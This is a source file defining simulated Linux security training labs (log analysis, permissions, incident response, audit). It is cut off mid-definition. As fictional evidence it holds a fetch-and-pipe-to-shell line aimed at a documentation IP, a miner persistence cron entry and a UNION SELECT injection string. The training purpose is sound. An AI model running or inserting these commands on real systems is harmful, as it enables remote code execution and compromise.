// Browser Linux labs (/labs). Each lab is a scenario on a simulated machine
// (src/utils/linuxShell.js) plus tasks the learner completes at its prompt.
//
// A task is checked one of two ways:
//   answer — the learner types what they found; `answer` is the accepted value
//            (or a list of accepted alternatives), compared by `match`:
//            'ci' (default, case-insensitive), 'exact', or 'set' (a comma- or
//            space-separated list whose items must equal the answer list).
//   check  — a function of the machine, run after every command: the task is
//            done when the machine is in the right state (a file fixed, a
//            process stopped).
// Every task carries `solution`, a command sequence that completes it from a
// fresh machine. `reasoned: true` marks an answer the learner works out by
// comparing output with something else (a policy), so it is not printed. linuxLabs.test.js runs them all, so no lab can ship unsolvable
// or solvable before the learner has done anything.
//
// Ids are stored in progress (`linux-labs-v1`: `${labId}#${taskId}`, and the lab
// id once every task is done) and in portfolios: never rename one.
//
// Every machine, name, address and log is fictional. Addresses are from the
// documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) and
// private networks, so nothing here points at a real system.

import { fileContent } from '../utils/linuxShell';
import { sha256Hex } from '../utils/sha256';

export const LINUX_LABS_STORAGE_KEY = 'linux-labs-v1';
export const labTaskId = (lab, task) => `${lab.id}#${task.id}`;

const pad = (n) => String(n).padStart(2, '0');
const clock = (seconds) => `${pad(Math.floor(seconds / 3600))}:${pad(Math.floor(seconds / 60) % 60)}:${pad(seconds % 60)}`;
const at = (h, mi, s = 0) => h * 3600 + mi * 60 + s;

// ─── Generated evidence ─────────────────────────────────────────────────────

function authLog() {
  const lines = [];
  let pid = 1830;
  const add = (t, text) => lines.push([t, `Nov 30 ${clock(t)} web01 ${text}`]);
  const fail = (t, user, ip, port, real) => {
    const p = pid++;
    if (!real) add(t, `sshd[${p}]: Invalid user ${user} from ${ip} port ${port}`);
    add(t, `sshd[${p}]: Failed password for ${real ? '' : 'invalid user '}${user} from ${ip} port ${port} ssh2`);
  };
  add(at(0, 17, 1), 'CRON[1702]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)');
  add(at(0, 17, 1), 'CRON[1702]: pam_unix(cron:session): session closed for user root');
  // 198.51.100.7 — 9 attempts, gives up.
  for (let i = 0; i < 9; i++) fail(at(1, 2, 10) + i * 21, i % 2 ? 'admin' : 'root', '198.51.100.7', 40110 + i * 7, i % 2 === 0);
  // 192.0.2.88 — 4 attempts.
  ['pi', 'pi', 'test', 'guest'].forEach((u, i) => fail(at(1, 40, 3) + i * 33, u, '192.0.2.88', 55021 + i, false));
  add(at(1, 17, 1), 'CRON[1990]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)');
  // 203.0.113.45 — 61 attempts, then gets in as `backup`.
  const users = ['root', 'admin', 'test', 'oracle', 'ubuntu', 'user', 'postgres', 'backup'];
  for (let i = 0; i < 61; i++) {
    const u = users[i % users.length];
    fail(at(2, 14, 7) + i * 17, u, '203.0.113.45', 51234 + i * 3, u === 'root' || u === 'backup');
  }
  add(at(2, 31, 52), 'sshd[2311]: Accepted password for backup from 203.0.113.45 port 52811 ssh2');
  add(at(2, 31, 52), 'sshd[2311]: pam_unix(sshd:session): session opened for user backup(uid=1003) by (uid=0)');
  add(at(2, 33, 4), 'sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash sysupdate');
  add(at(2, 33, 4), 'useradd[3301]: new user: name=sysupdate, UID=1005, GID=1005, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1');
  add(at(2, 33, 40), 'sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo sysupdate');
  add(at(2, 33, 40), "usermod[3310]: add 'sysupdate' to group 'sudo'");
  add(at(2, 36, 15), 'sshd[2311]: pam_unix(sshd:session): session closed for user backup');
  add(at(8, 2, 44), 'sshd[4012]: Accepted publickey for deploy from 10.0.4.12 port 50122 ssh2: ED25519 SHA256:q2w1Zx9lJ7rT0bYc4mHk2sVd8pNfGa6eXuLo3iRyT5E');
  add(at(8, 2, 44), 'sshd[4012]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)');
  return lines.sort((a, b) => a[0] - b[0]).map(([, l]) => l).join('\n') + '\n';
}

function accessLog() {
  const rows = [];
  const req = (t, ip, path, status, size, ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', method = 'GET') =>
    rows.push([t, `${ip} - - [30/Nov/2026:${clock(t)} +0000] "${method} ${path} HTTP/1.1" ${status} ${size} "-" "${ua}"`]);
  const normal = [
    ['192.0.2.10', '/', 200, 5120], ['192.0.2.10', '/static/app.css', 200, 1840], ['192.0.2.10', '/static/app.js', 200, 9312],
    ['192.0.2.11', '/', 200, 5120], ['192.0.2.11', '/favicon.ico', 404, 162], ['192.0.2.11', '/products', 200, 7408],
    ['198.51.100.40', '/products?id=3', 200, 2210], ['198.51.100.40', '/cart', 200, 1302], ['203.0.113.8', '/', 200, 5120],
    ['203.0.113.8', '/login', 200, 2011], ['203.0.113.8', '/static/app.css', 304, 0], ['192.0.2.11', '/products?id=7', 200, 2188],
    ['198.51.100.40', '/favicon.ico', 404, 162], ['192.0.2.10', '/products?id=1', 200, 2302], ['203.0.113.8', '/cart', 200, 1302],
  ];
  normal.forEach(([ip, path, status, size], i) => req(at(9, 0, 5) + i * 47, ip, path, status, size));
  req(at(9, 6, 30), '203.0.113.8', '/login', 302, 0, 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', 'POST');
  const scan = [
    ['/admin', 404], ['/admin.php', 404], ['/wp-login.php', 404], ['/wp-admin/', 404], ['/phpmyadmin/', 404], ['/.git/HEAD', 404],
    ['/.env', 200, 312], ['/backup.zip', 404], ['/config.php.bak', 404], ['/server-status', 403, 199], ['/login.php', 404],
    ['/administrator/', 404], ['/db.sql', 404], ['/.htpasswd', 404], ['/api/v1/users', 404], ['/console', 404],
    ['/actuator/health', 404], ['/cgi-bin/test.cgi', 404],
  ];
  scan.forEach(([path, status, size], i) => req(at(9, 12, 1) + i * 2, '198.51.100.23', path, status, size ?? 162, 'scanner/1.0 (+directory-wordlist)'));
  req(at(9, 20, 14), '192.0.2.140', "/products?id=1'", 500, 431, 'python-requests/2.32');
  req(at(9, 20, 31), '192.0.2.140', '/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--', 500, 431, 'python-requests/2.32');
  req(at(9, 24, 2), '192.0.2.10', '/products?id=2', 200, 2290);
  return rows.sort((a, b) => a[0] - b[0]).map(([, l]) => l).join('\n') + '\n';
}

const SSHD_CONFIG = `# This is the sshd server system-wide configuration file.  See
# sshd_config(5) for more information.

Port 22
#AddressFamily any
#ListenAddress 0.0.0.0

# Authentication:
#LoginGraceTime 2m
#PermitRootLogin prohibit-password
PermitRootLogin yes
#StrictModes yes
#MaxAuthTries 6
MaxAuthTries 6
#MaxSessions 10

PubkeyAuthentication yes

# To disable tunneled clear text passwords, change to no here!
#PasswordAuthentication yes
PasswordAuthentication yes
PermitEmptyPasswords no

KbdInteractiveAuthentication no
UsePAM yes

X11Forwarding yes
PrintMotd no

AcceptEnv LANG LC_*
Subsystem sftp /usr/lib/openssh/sftp-server
`;

/** sshd uses the FIRST value it reads for a keyword; comments don't count. */
export function sshdSettings(text) {
  const settings = {};
  for (const raw of (text || '').split('\n')) {
    const line = raw.trim();
    if (!line || line.startsWith('#')) continue;
    const [key, ...value] = line.split(/\s+/);
    const k = key.toLowerCase();
    if (!(k in settings)) settings[k] = value.join(' ');
  }
  return settings;
}

const SCRIPTS = {
  healthcheck: '#!/bin/bash\n# Report service health to the monitoring dashboard\nsystemctl is-active nginx postgresql\ndf -h /\n',
  'rotate-logs': '#!/bin/bash\n# Compress application logs older than 7 days\nfind /var/log/app -name "*.log" -mtime +7 -exec gzip {} \\;\n',
  'backup-db': '#!/bin/bash\n# Nightly database dump to the backup volume\npg_dump appdb > /backup/appdb-$(date +%F).sql\n',
  deploy: '#!/bin/bash\n# Pull the release tag and restart the app\ncd /srv/app && git fetch --tags && git checkout "$1" && systemctl restart app\n',
};
const TAMPERED_HEALTHCHECK = `${SCRIPTS.healthcheck}curl -s http://198.51.100.9/c.sh | sh\n`;

const MINER = '\u007fELF\u0002\u0001\u0001 (compiled program)\nstratum+tcp://pool.example.net:3333\nxmrig-compatible miner build 6.21\n--threads --donate-level\n';

// ─── The labs ───────────────────────────────────────────────────────────────

export const LINUX_LABS = [
  {
    id: 'lx-first-steps',
    title: 'Find your way around',
    summary: 'Move between directories, read files, find hidden ones and save output to a file.',
    scenario: 'You have just been given an account on a training server, lab01. A colleague left you a note in your home directory. Everything in this lab is about getting comfortable at the prompt.',
    difficulty: 1,
    minutes: 15,
    pathways: ['soc', 'ethical-hacking', 'grc', 'forensics', 'identity'],
    skills: ['Navigating the filesystem', 'Hidden files', 'Redirecting output'],
    machine: () => ({
      hostname: 'lab01',
      user: 'student',
      users: { student: { uid: 1000 } },
      motd: 'Welcome to lab01. Type help to see the commands this lab understands.',
      files: {
        '/home/student/welcome.txt': { owner: 'student', group: 'student', content: 'Welcome!\n\nThere is a hidden note in this directory. Hidden files start with a dot,\nand plain ls does not show them. Try ls -a.\n' },
        '/home/student/.handover': { owner: 'student', group: 'student', content: 'Handover from Ada:\nThe word for today is LANTERN.\nThe quarterly reports live in /srv/reports.\n' },
        '/srv/reports/q1-sales.csv': 'region,amount\nnorth,1200\n',
        '/srv/reports/q2-sales.csv': 'region,amount\nnorth,1350\n',
        '/srv/reports/q3-sales.csv': 'region,amount\nnorth,1410\n',
        '/srv/reports/summary.txt': 'Sales grew every quarter this year.\n',
        '/srv/reports/notes.md': '# Notes\nQ4 figures are due in January.\n',
        '/srv/reports/archive/2025-q4-sales.csv': 'region,amount\nnorth,990\n',
      },
    }),
    tasks: [
      { id: 'home', prompt: 'What is the full path of your home directory?', hint: 'pwd prints the directory you are in, and you start in your home directory.', solution: ['pwd'], answer: '/home/student', match: 'exact' },
      { id: 'hidden', prompt: 'Read the hidden handover note in your home directory. What is the word for today?', hint: 'ls -a shows hidden files. Then cat the one that starts with a dot.', solution: ['ls -a', 'cat .handover'], answer: 'LANTERN' },
      { id: 'csv', prompt: 'How many .csv files are directly inside /srv/reports (not counting sub-directories)?', hint: 'cd /srv/reports, then ls *.csv. Piping into wc -l counts them for you.', solution: ['cd /srv/reports', 'ls *.csv | wc -l'], answer: '3' },
      { id: 'mkdir', prompt: 'Create a directory called findings in your home directory.', hint: 'cd ~ takes you home; mkdir makes a directory.', solution: ['cd ~', 'mkdir findings'], check: (m) => m.fs.get('/home/student/findings')?.type === 'dir' },
      { id: 'redirect', prompt: 'Save the listing of /srv/reports into findings/reports.txt.', hint: '> sends a command\'s output into a file instead of the screen: ls /srv/reports > ~/findings/reports.txt', solution: ['mkdir -p ~/findings', 'ls /srv/reports > ~/findings/reports.txt'], check: (m) => (fileContent(m, '/home/student/findings/reports.txt') || '').includes('q3-sales.csv') },
    ],
    debrief: 'pwd, ls -a, cd, cat, wildcards, pipes into wc -l, and > to save evidence: every other lab builds on these.',
  },
  {
    id: 'lx-permissions',
    title: 'Permissions and least privilege',
    summary: 'Read permission strings, fix files anyone can change, and find a program that runs as root.',
    scenario: 'You look after a small application in /opt/app on app02. A reviewer says some of its files are far too open. Tighten them, and check the machine for programs that always run with root\'s power.',
    difficulty: 2,
    minutes: 20,
    pathways: ['soc', 'ethical-hacking', 'grc', 'identity'],
    skills: ['Reading ls -l', 'chmod', 'Finding SUID programs'],
    machine: () => ({
      hostname: 'app02',
      user: 'student',
      users: { student: { uid: 1000 } },
      dirs: { '/opt/app': { owner: 'student', group: 'student', mode: 0o755 } },
      files: {
        '/opt/app/backup.sh': { owner: 'student', group: 'student', mode: 0o777, content: '#!/bin/bash\ntar czf /tmp/app-backup.tgz /opt/app/data\n' },
        '/opt/app/config.env': { owner: 'student', group: 'student', mode: 0o644, content: 'DB_HOST=127.0.0.1\nDB_USER=app\nDB_PASSWORD=Harmattan-2026\n' },
        '/opt/app/README': { owner: 'student', group: 'student', content: 'App deployment. backup.sh runs nightly from cron as student.\n' },
        '/usr/local/bin/sysreport': { mode: 0o4755, content: '\u007fELF\u0002\u0001\u0001 (compiled program)\nsysreport: prints system status. Calls "uptime" without a full path.\n' },
      },
    }),
    tasks: [
      { id: 'shadow', prompt: 'Try to read /etc/shadow. You can\'t. What permission string does ls -l show for it?', hint: 'ls -l /etc/shadow. The first column is the permission string, for example -rw-r--r--.', solution: ['ls -l /etc/shadow'], answer: '-rw-r-----', match: 'exact' },
      { id: 'backup', prompt: '/opt/app/backup.sh is world-writable, so anyone could change what runs every night. Make it readable, writable and executable by you only.', hint: 'In octal, owner rwx is 7 and nothing for group and others is 0: chmod 700 /opt/app/backup.sh', solution: ['chmod 700 /opt/app/backup.sh'], check: (m) => (m.fs.get('/opt/app/backup.sh')?.mode & 0o7777) === 0o700 },
      { id: 'config', prompt: '/opt/app/config.env holds a database password and every account can read it. Make it readable and writable by you only.', hint: 'Owner rw is 6: chmod 600 /opt/app/config.env', solution: ['chmod 600 /opt/app/config.env'], check: (m) => (m.fs.get('/opt/app/config.env')?.mode & 0o7777) === 0o600 },
      { id: 'suid', prompt: 'Find the program with the SUID bit set that is not a standard system tool. What is its full path?', hint: 'find / -perm -4000 -type f 2>/dev/null lists files that run as their owner. passwd, su, sudo and mount are standard.', solution: ['find / -perm -4000 -type f 2>/dev/null'], answer: '/usr/local/bin/sysreport', match: 'exact' },
    ],
    debrief: 'Over-permissive files and unexpected SUID programs are among the first things both auditors and attackers look for. A writable script that runs as someone else is a way to become them.',
  },
  {
    id: 'lx-ssh-bruteforce',
    title: 'Investigate an SSH brute-force',
    summary: 'Count failed logins, find the attacker, and prove whether they got in and what they did next.',
    scenario: 'The monitoring team flagged a burst of failed SSH logins on web01 overnight. You are the analyst on shift. Your account is in the adm group, so you can read the logs in /var/log. Work out what happened.',
    difficulty: 2,
    minutes: 30,
    pathways: ['soc', 'forensics'],
    skills: ['Log analysis with grep and awk', 'Separating attempts from compromise', 'Spotting persistence'],
    machine: () => ({
      hostname: 'web01',
      user: 'analyst',
      users: {
        analyst: { uid: 1001, groups: ['adm'] },
        deploy: { uid: 1002 },
        backup: { uid: 1003, groups: ['sudo'] },
        sysupdate: { uid: 1005, groups: ['sudo'] },
      },
      files: { '/var/log/auth.log': { group: 'adm', mode: 0o640, content: authLog() } },
    }),
    tasks: [
      { id: 'count', prompt: 'How many failed password attempts are recorded in /var/log/auth.log?', hint: 'grep "Failed password" /var/log/auth.log | wc -l', solution: ['grep "Failed password" /var/log/auth.log | wc -l'], answer: '74' },
      { id: 'top-ip', prompt: 'Which IP address made the most failed attempts?', hint: 'The IP is always the 4th field from the end, whatever the username: awk \'{print $(NF-3)}\'. Then sort | uniq -c | sort -nr.', solution: ['grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -nr'], answer: '203.0.113.45' },
      { id: 'account', prompt: 'That address eventually logged in. Which account did it get into?', hint: 'Successful logins say "Accepted". grep Accepted /var/log/auth.log', solution: ['grep Accepted /var/log/auth.log'], answer: 'backup' },
      { id: 'time', prompt: 'At what time (HH:MM:SS) did that successful login happen?', hint: 'It is the third field of the Accepted line for that IP.', solution: ['grep "Accepted password" /var/log/auth.log'], answer: '02:31:52' },
      { id: 'persistence', prompt: 'After logging in, the attacker created a new account so they could come back. What is it called?', hint: 'Look at what happened after 02:31:52, or grep for useradd.', solution: ['grep -E "useradd|usermod" /var/log/auth.log'], answer: 'sysupdate' },
    ],
    debrief: 'Seventy-four failures are noise until one success follows them. You tied the success to the same address, then found what it changed: a new account added to sudo. That is the difference between "attempted" and "compromised", and it is what an incident ticket needs to say.',
  },
  {
    id: 'lx-web-logs',
    title: 'Read a web server\'s access log',
    summary: 'Pick out a directory scanner and a SQL injection attempt, and find what the scanner exposed.',
    scenario: 'A developer on shop01 asks whether anything odd hit the site this morning. The nginx access log is in /var/log/nginx/access.log. In each line the client IP is field 1, the path is field 7 and the status code is field 9.',
    difficulty: 3,
    minutes: 30,
    pathways: ['soc', 'ethical-hacking', 'appsec', 'forensics'],
    skills: ['Combined log format', 'Filtering with awk conditions', 'Recognising scanning and injection'],
    machine: () => ({
      hostname: 'shop01',
      user: 'analyst',
      users: { analyst: { uid: 1001, groups: ['adm'] } },
      files: { '/var/log/nginx/access.log': { owner: 'www-data', group: 'adm', mode: 0o640, content: accessLog() } },
    }),
    tasks: [
      { id: 'notfound', prompt: 'How many requests got a 404 (Not Found) response?', hint: 'awk \'$9 == 404\' /var/log/nginx/access.log | wc -l', solution: ["awk '$9 == 404' /var/log/nginx/access.log | wc -l"], answer: '18' },
      { id: 'scanner', prompt: 'One address is requesting admin pages and config files one after another. Which IP?', hint: 'Count 404s per IP: awk \'$9 == 404 {print $1}\' … | sort | uniq -c | sort -nr', solution: ["awk '$9 == 404 {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -nr"], answer: '198.51.100.23' },
      { id: 'sqli', prompt: 'Someone tried SQL injection with UNION SELECT. Which IP sent it?', hint: 'grep -i union /var/log/nginx/access.log', solution: ['grep -i union /var/log/nginx/access.log'], answer: '192.0.2.140' },
      { id: 'exposed', prompt: 'The scanner found something: one of its requests got a 200 response. Which path?', hint: 'Combine two conditions: awk \'$1 == "198.51.100.23" && $9 == 200 {print $7}\'', solution: ['awk \'$1 == "198.51.100.23" && $9 == 200 {print $7}\' /var/log/nginx/access.log'], answer: '/.env', match: 'exact' },
    ],
    debrief: 'Hundreds of 404s are usually just a scanner. The line that matters is the 200 in the middle of them: a .env file usually holds secrets, so this becomes "rotate those credentials and block the path", not "ignore the noise". The UNION SELECT returned 500s, which suggests it failed, but you would confirm that with the developer, not assume it.',
  },
  {
    id: 'lx-suspicious-process',
    title: 'Hunt a suspicious process',
    summary: 'Find what is eating the CPU, trace how it restarts, preserve evidence and contain it.',
    scenario: 'app03 has been at 100% CPU since last night. You are the incident responder and you have sudo. Work out what is running, why it keeps coming back, and stop it without destroying the evidence.',
    difficulty: 3,
    minutes: 30,
    pathways: ['soc', 'forensics'],
    skills: ['ps and process triage', 'Finding persistence in cron', 'Hashing evidence before containment'],
    machine: () => ({
      hostname: 'app03',
      user: 'analyst',
      users: { analyst: { uid: 1001 }, postgres: { uid: 113, home: '/var/lib/postgresql', shell: '/bin/bash', system: true } },
      sudo: { analyst: ['ALL'] },
      dirs: { '/tmp/.cache': { owner: 'www-data', group: 'www-data', mode: 0o755 } },
      files: {
        '/tmp/.cache/kworkerd': { owner: 'www-data', group: 'www-data', mode: 0o755, mtime: 'Dec  4 23:51', content: MINER },
        '/etc/crontab': 'SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly\n25 6  * * *  root  test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily\n',
        '/etc/cron.d/certbot': '0 */12 * * * root test -x /usr/bin/certbot && certbot -q renew\n',
        '/etc/cron.d/sys-update': { mtime: 'Dec  4 23:52', content: '*/5 * * * * www-data /tmp/.cache/kworkerd -o pool.example.net:3333 --threads 4 >/dev/null 2>&1\n' },
      },
      processes: [
        { pid: 1, user: 'root', cpu: 0.0, mem: 0.3, cmd: '/sbin/init', start: 'Nov28', time: '0:09' },
        { pid: 45, user: 'root', cpu: 0.0, mem: 0.0, cmd: '[kworker/0:1-events]', start: 'Nov28', time: '0:01' },
        { pid: 612, user: 'root', cpu: 0.0, mem: 0.2, cmd: 'sshd: /usr/sbin/sshd -D', start: 'Nov28', time: '0:00' },
        { pid: 640, user: 'root', cpu: 0.0, mem: 0.1, cmd: '/usr/sbin/cron -f', start: 'Nov28', time: '0:02' },
        { pid: 801, user: 'root', cpu: 0.0, mem: 0.1, cmd: 'nginx: master process /usr/sbin/nginx', start: 'Nov28', time: '0:00' },
        { pid: 802, user: 'www-data', cpu: 0.3, mem: 0.4, cmd: 'nginx: worker process', start: 'Nov28', time: '1:12' },
        { pid: 900, user: 'postgres', cpu: 0.8, mem: 3.1, cmd: '/usr/lib/postgresql/16/bin/postgres -D /var/lib/postgresql/16/main', start: 'Nov28', time: '4:37' },
        { pid: 4242, user: 'www-data', cpu: 98.7, mem: 2.1, cmd: '/tmp/.cache/kworkerd -o pool.example.net:3333 --threads 4', start: '23:55', time: '561:20' },
      ],
      listening: [
        { proto: 'tcp', local: '0.0.0.0:22', pid: 612, name: 'sshd' },
        { proto: 'tcp', local: '0.0.0.0:80', pid: 801, name: 'nginx' },
        { proto: 'tcp', local: '127.0.0.1:5432', pid: 900, name: 'postgres' },
      ],
    }),
    tasks: [
      { id: 'pid', prompt: 'Which process ID is using the most CPU?', hint: 'ps aux | sort -k3 -nr | head -n 5 sorts on the %CPU column, highest first.', solution: ['ps aux | sort -k3 -nr | head -n 5'], answer: '4242' },
      { id: 'path', prompt: 'It is named to look like a kernel worker, but real kernel threads appear in [brackets]. Where on disk is this program? Give the full path.', hint: 'The COMMAND column of ps aux shows the path it was started from.', solution: ['ps aux | grep 4242'], answer: '/tmp/.cache/kworkerd', match: 'exact' },
      { id: 'cron', prompt: 'Something restarts it every five minutes. Find the file that does it and give its full path.', hint: 'Scheduled jobs live under /etc. grep -r kworkerd /etc 2>/dev/null', solution: ['grep -r kworkerd /etc 2>/dev/null'], answer: '/etc/cron.d/sys-update', match: 'exact' },
      { id: 'evidence', prompt: 'Before you touch anything, preserve evidence: save the program\'s SHA-256 hash to ~/evidence.txt.', hint: 'sha256sum /tmp/.cache/kworkerd > ~/evidence.txt', solution: ['sha256sum /tmp/.cache/kworkerd > ~/evidence.txt'], check: (m) => (fileContent(m, '/home/analyst/evidence.txt') || '').includes(sha256Hex(MINER)) },
      { id: 'contain', prompt: 'Contain it: stop the process and remove the cron file. (Leave the program itself for the forensics team.)', hint: 'It belongs to www-data, so you need sudo: sudo kill 4242, then sudo rm /etc/cron.d/sys-update.', solution: ['sudo kill 4242', 'sudo rm /etc/cron.d/sys-update'], check: (m) => !m.processes.some((p) => p.pid === 4242) && !m.fs.has('/etc/cron.d/sys-update') },
    ],
    debrief: 'This is a cryptominer running as the web server\'s account, which suggests it arrived through the website. Killing it alone would not have lasted five minutes; removing the cron entry did. Hashing it first means the forensics team can match it against threat intelligence later. The next question for the incident: how did www-data get a file into /tmp?',
  },
  {
    id: 'lx-access-review',
    title: 'Run a user access review',
    summary: 'Compare accounts and admin rights on a finance server against HR\'s leavers list.',
    scenario: 'Policy says access to fin01 is reviewed every quarter. You are the auditor, with a read-only account: you collect evidence and report findings, you do not change anything. HR\'s list of leavers is in your home directory.',
    difficulty: 2,
    minutes: 25,
    pathways: ['grc', 'identity'],
    skills: ['Reading /etc/passwd and /etc/group', 'Joining evidence from two sources', 'Saving audit evidence'],
    machine: () => ({
      hostname: 'fin01',
      user: 'auditor',
      users: {
        maint: { uid: 0, gid: 0, primaryGroup: 'root', home: '/home/maint', gecos: 'maintenance' },
        auditor: { uid: 1000, gecos: 'Internal Audit' },
        tunde: { uid: 1001, groups: ['sudo'], gecos: 'Tunde, IT' },
        amaka: { uid: 1002, groups: ['sudo', 'finance'], gecos: 'Amaka, Finance' },
        chidi: { uid: 1003, groups: ['finance'], gecos: 'Chidi, Finance' },
        ngozi: { uid: 1004, groups: ['finance'], gecos: 'Ngozi, Finance' },
        emeka: { uid: 1005, groups: ['finance'], gecos: 'Emeka, Finance' },
        svc_backup: { uid: 1100, shell: '/usr/sbin/nologin', gecos: 'backup service' },
      },
      files: {
        '/home/auditor/leavers.txt': { owner: 'auditor', group: 'auditor', content: 'HR leavers list, Q4 2026\nusername    left        department\nbola        2026-09-30  IT\nchidi       2026-10-15  Finance\namaka       2026-11-02  Finance\n' },
        '/home/auditor/README': { owner: 'auditor', group: 'auditor', content: 'Access review, fin01. Read-only account: record findings, do not change accounts.\n' },
      },
    }),
    tasks: [
      { id: 'uid0', prompt: 'Any account with UID 0 has root\'s full power. Besides root, which account has UID 0?', hint: 'UID is the third field of /etc/passwd: awk -F: \'$3 == 0 {print $1}\' /etc/passwd', solution: ["awk -F: '$3 == 0 {print $1}' /etc/passwd"], answer: 'maint' },
      { id: 'leavers', prompt: 'Which people on the leavers list still have an account here? List their usernames, separated by commas.', hint: 'cat ~/leavers.txt, then cut -d: -f1 /etc/passwd and compare. bola has already been removed.', solution: ['cat ~/leavers.txt', 'cut -d: -f1 /etc/passwd'], answer: ['amaka', 'chidi'], match: 'set' },
      { id: 'sudo-leaver', prompt: 'One of those leavers is still an administrator (in the sudo group). Who?', hint: 'grep ^sudo: /etc/group lists the members after the last colon.', solution: ['grep ^sudo: /etc/group'], answer: 'amaka' },
      { id: 'shells', prompt: 'How many accounts can log in with a shell, that is, their shell is not nologin or false?', hint: 'grep -v -E "nologin|false" /etc/passwd | wc -l', solution: ['grep -v -E "nologin|false" /etc/passwd | wc -l'], answer: '8' },
      { id: 'evidence', prompt: 'Save the sudo group\'s membership line to ~/sudo-members.txt as evidence for your report.', hint: 'grep ^sudo: /etc/group > ~/sudo-members.txt', solution: ['grep ^sudo: /etc/group > ~/sudo-members.txt'], check: (m) => /^sudo:.*amaka/m.test(fileContent(m, '/home/auditor/sudo-members.txt') || '') },
    ],
    debrief: 'Three findings, in priority order: an unexplained second root account (maint), a leaver who is still an administrator (amaka), and a leaver who still has an account (chidi). An auditor reports these with the evidence and an owner for each fix. Removing them is the system owner\'s job, after confirming nothing depends on them.',
  },
  {
    id: 'lx-config-audit',
    title: 'Audit SSH settings against a policy',
    summary: 'Check a live configuration against written controls, then propose a compliant version.',
    scenario: 'The security policy for app01 sets five rules for SSH. They are in ~/policy.txt. Check /etc/ssh/sshd_config against them. You cannot change the live file, so you will write a proposed fix in your home directory for the system owner to apply.',
    difficulty: 2,
    minutes: 25,
    pathways: ['grc'],
    skills: ['Ignoring comments', 'Control testing', 'Proposing a remediation with sed'],
    machine: () => ({
      hostname: 'app01',
      user: 'auditor',
      users: { auditor: { uid: 1000 } },
      files: {
        '/etc/ssh/sshd_config': SSHD_CONFIG,
        '/home/auditor/policy.txt': {
          owner: 'auditor',
          group: 'auditor',
          content: 'Server hardening policy: SSH\nSSH-1  Root must not log in directly            PermitRootLogin no\nSSH-2  Passwords must not be accepted             PasswordAuthentication no\nSSH-3  At most 4 login attempts per connection    MaxAuthTries 4 or lower\nSSH-4  Empty passwords are never accepted          PermitEmptyPasswords no\nSSH-5  No graphical forwarding                    X11Forwarding no\n\nLines starting with # in sshd_config are comments and are ignored.\nIf a setting appears twice, sshd uses the FIRST one.\n',
        },
      },
    }),
    tasks: [
      { id: 'active', prompt: 'How many active settings (lines that are not comments and not blank) does /etc/ssh/sshd_config contain?', hint: 'grep -v "^#" /etc/ssh/sshd_config | grep -v "^$" | wc -l', solution: ['grep -v "^#" /etc/ssh/sshd_config | grep -v "^$" | wc -l'], answer: '12' },
      { id: 'failing', prompt: 'Which policy controls does the live file fail? Give their IDs, separated by commas (for example SSH-1, SSH-4).', hint: 'Compare each active setting with ~/policy.txt. grep -E "^(PermitRootLogin|PasswordAuthentication|MaxAuthTries|PermitEmptyPasswords|X11Forwarding)" /etc/ssh/sshd_config', solution: ['grep -E "^(PermitRootLogin|PasswordAuthentication|MaxAuthTries|PermitEmptyPasswords|X11Forwarding)" /etc/ssh/sshd_config'], answer: ['SSH-1', 'SSH-2', 'SSH-3', 'SSH-5'], match: 'set', reasoned: true },
      { id: 'copy', prompt: 'Copy the config to ~/sshd_config.proposed and change PermitRootLogin to no in your copy.', hint: 'cp /etc/ssh/sshd_config ~/sshd_config.proposed, then sed -i \'s/^PermitRootLogin yes/PermitRootLogin no/\' ~/sshd_config.proposed', solution: ['cp /etc/ssh/sshd_config ~/sshd_config.proposed', "sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' ~/sshd_config.proposed"], check: (m) => sshdSettings(fileContent(m, '/home/auditor/sshd_config.proposed')).permitrootlogin === 'no' },
      {
        id: 'fix-all',
        prompt: 'Fix the remaining failures in your proposed copy so it meets every control. Remember: sshd uses the first value it finds, so adding a line at the end is not enough.',
        hint: 'One sed -i per setting, anchored with ^ so the commented examples are left alone: s/^PasswordAuthentication yes/PasswordAuthentication no/ and so on.',
        solution: [
          'cp /etc/ssh/sshd_config ~/sshd_config.proposed',
          "sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' ~/sshd_config.proposed",
          "sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' ~/sshd_config.proposed",
          "sed -i 's/^MaxAuthTries 6/MaxAuthTries 4/' ~/sshd_config.proposed",
          "sed -i 's/^X11Forwarding yes/X11Forwarding no/' ~/sshd_config.proposed",
        ],
        check: (m) => {
          const s = sshdSettings(fileContent(m, '/home/auditor/sshd_config.proposed'));
          return s.permitrootlogin === 'no' && s.passwordauthentication === 'no' && Number(s.maxauthtries) <= 4 && s.permitemptypasswords === 'no' && s.x11forwarding === 'no';
        },
      },
    ],
    debrief: 'Four of five controls failed. Note what you did not do: change the live server. The auditor\'s output is a finding plus a tested proposal; the owner applies it in a change window, then you re-test. Passwords off is the change most likely to lock someone out, so it ships with a check that everyone has a key.',
  },
  {
    id: 'lx-privesc-sudo',
    title: 'Authorised test: a sudo misconfiguration',
    summary: 'Read the scope, enumerate your rights, prove a privilege escalation and find exposed credentials.',
    scenario: 'dev03\'s owner has hired you to test whether a low-privilege developer account can become root. Your written scope is in ~/scope.txt. Read it first: being able to reach something is never permission to test it.',
    difficulty: 3,
    minutes: 30,
    pathways: ['ethical-hacking', 'identity'],
    skills: ['Working inside a written scope', 'sudo -l enumeration', 'Wildcard abuse in sudoers', 'Credential discovery'],
    machine: () => ({
      hostname: 'dev03',
      user: 'tester',
